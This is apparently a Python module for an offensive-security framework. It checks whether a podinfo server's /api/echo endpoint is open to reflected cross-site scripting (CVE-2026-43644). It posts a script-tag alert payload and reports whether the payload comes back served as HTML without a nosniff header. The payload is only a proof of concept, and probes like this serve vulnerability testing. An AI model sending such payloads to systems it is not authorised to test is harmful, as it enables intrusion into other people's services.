#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-43644 — podinfo /api/echo MIME sniffing reflected XSS."""

from __future__ import annotations

import secrets

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "podinfo CVE-2026-43644 echo XSS probe",
        "description": (
            "Posts HTML/script body to /api/echo and checks for text/html "
            "response without X-Content-Type-Options nosniff."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-43644"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-43644"],
        "tags": ["podinfo", "xss", "cve-2026-43644", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["vuln_proof"],
            "chain": {
                "suggested_followups": ["scanner/http/podinfo_cve_2026_43644_detect"],
            },
        },
    }

    def run(self):
        marker = secrets.token_hex(4)
        body_in = f"<script>alert(document.domain)</script>{marker}"
        r = self.http_request(
            "POST",
            "/api/echo",
            headers={"Content-Type": "text/plain"},
            data=body_in,
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 202:
            print_error("echo endpoint unexpected status")
            return False
        out = r.text or ""
        ct = str(r.headers.get("Content-Type", "")).lower()
        headers_l = "\n".join(f"{k}: {v}" for k, v in r.headers.items()).lower()
        if marker not in out or "<script>" not in out:
            print_error("Body not reflected")
            return False
        if "text/html" not in ct:
            print_error("Not served as text/html (likely patched)")
            return False
        if "nosniff" in headers_l:
            print_error("nosniff present (patched)")
            return False
        print_success("podinfo echoes script as text/html without nosniff")
        print_status(out[:300])
        self.set_info(severity="medium", cve="CVE-2026-43644")
        return True